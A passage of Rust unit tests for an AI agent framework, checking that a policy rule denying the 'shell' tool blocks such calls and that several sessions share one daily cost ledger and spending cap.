        config.llm.providers = vec![zeph_core::config::ProviderEntry {
            provider_type: zeph_core::config::ProviderKind::Ollama,
            base_url: Some("http://127.0.0.1:1".to_owned()),
            model: Some("test-model".to_owned()),
            ..Default::default()
        }];
        config.memory.sqlite_path = ":memory:".to_owned();
        config.tools.policy = zeph_tools::PolicyConfig {
            enabled: true,
            default_effect: zeph_tools::DefaultEffect::Allow,
            rules: vec![zeph_tools::PolicyRuleConfig {
                effect: zeph_tools::PolicyEffect::Deny,
                tool: "shell".into(),
                paths: vec![],
                env: vec![],
                trust_level: None,
                args_match: None,
                capabilities: vec![],
            }],
            ..Default::default()
        };

        let app = crate::bootstrap::AppBuilder::for_test(config);
        let cancel = tokio_util::sync::CancellationToken::new();
        let supervisor = std::sync::Arc::new(zeph_common::TaskSupervisor::new(cancel));

        let (serve_deps, _acp_deps, _keepalive) =
            Box::pin(crate::acp::build_combined_deps(&app, &supervisor))
                .await
                .expect("build_combined_deps must succeed against a mock-provider AppBuilder");

        assert!(
            serve_deps.policy_gate_pieces.policy_enforcer.is_some(),
            "the [tools.policy] deny rule must compile into ServeAgentDeps::policy_gate_pieces \
             via assemble_serve_deps, same as the standalone serve path"
        );

        let session_id = zeph_common::SessionId::new("combined-mode-policy-test-session");
        let cid = serve_deps
            .memory
            .sqlite()
            .create_conversation()
            .await
            .unwrap();
        let (_, build_agent) =
            Box::pin(build_agent_factory(serve_deps, session_id, cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let agent = build_agent(channel);

        let result = agent
            .tool_executor_arc()
            .execute_tool_call_erased(&make_tool_call("shell"))
            .await;
        assert_matches!(
            result,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "a [tools.policy] deny rule for \"shell\" must block the call through a \
             combined-mode (`serve --acp`) /sessions-built agent's executor — the deps-level \
             assertion above proves construction, this proves the wrap is actually reachable; \
             got {result:?}"
        );
    }

    /// #7243: sessions built from one `ServeAgentDeps` ledger share the daily spend (and so
    /// `max_daily_cents`), while each session keeps its own `session_spend`.
    #[tokio::test]
    async fn build_agent_factory_sessions_share_one_daily_ledger() {
        use zeph_common::money::Cents;
        use zeph_llm::provider::TokenUsage;

        let memory = make_memory().await;
        let ledger = zeph_core::cost::DailyLedger::new();
        let mut agents = Vec::new();
        for name in ["ledger-session-a", "ledger-session-b"] {
            let cid = memory.sqlite().create_conversation().await.unwrap();
            let config = zeph_core::config::Config::default();
            let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
            let (condenser, token_counter) = make_test_condenser();
            let mut deps = make_gate_test_deps(
                Arc::clone(&memory),
                session_config,
                condenser,
                token_counter,
                crate::agent_setup::PolicyGatePieces::default(),
            );
            deps.cost_config = zeph_config::CostConfig {
                enabled: true,
                max_daily_cents: 1,
            };
            deps.cost_ledger = ledger.clone();
            let (_, build_agent) = Box::pin(build_agent_factory(
                deps,
                zeph_common::SessionId::new(name),
                cid,
                false,
            ))
            .await;
            let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
            agents.push(build_agent(channel));
        }

        let first = agents[0].cost_tracker().expect("cost tracking enabled");
        let second = agents[1].cost_tracker().expect("cost tracking enabled");
        assert!(second.check_budget().is_ok());

        let usage = TokenUsage {
            input: 10_000_000,
            ..TokenUsage::default()
        };
        first.record_usage(
            "p",
            "cloud",
            "claude-opus-4-6",
            usage,
            zeph_config::ServiceSpeed::Standard,
        );

        assert!(first.session_spend() > Cents::ZERO);
        assert_eq!(second.session_spend(), Cents::ZERO);
        assert_eq!(second.current_spend(), first.current_spend());
        assert!(second.check_budget().is_err());
    }
}
